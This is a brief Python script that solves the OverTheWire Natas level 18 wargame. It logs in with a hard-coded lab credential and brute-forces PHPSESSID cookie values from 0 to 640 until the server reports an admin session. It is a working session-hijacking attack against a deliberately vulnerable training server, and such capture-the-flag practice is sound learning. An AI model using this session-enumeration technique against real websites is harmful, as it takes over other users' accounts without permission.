import requests
from bs4 import BeautifulSoup

def fetch(i):
    response = requests.post(
        'http://natas18.natas.labs.overthewire.org/',
        auth=('natas18', '6OG1PbKdVjyBlpxgD4DDbRG6ZLlCGgCJ'),
        params={
            # 'username': 'admin',
            # 'password': 'a',
            'debug': True,
        },
        cookies={
            'PHPSESSID': str(i),
        },
    )
    return BeautifulSoup(response.text, 'lxml').find(id='content')


for i in range(640 + 1):
    content = fetch(i)
    if 'You are an admin' in content.text:
        print(f'find at {i}')
        print(content)
        break
    else:
        print(f'not with {i}')
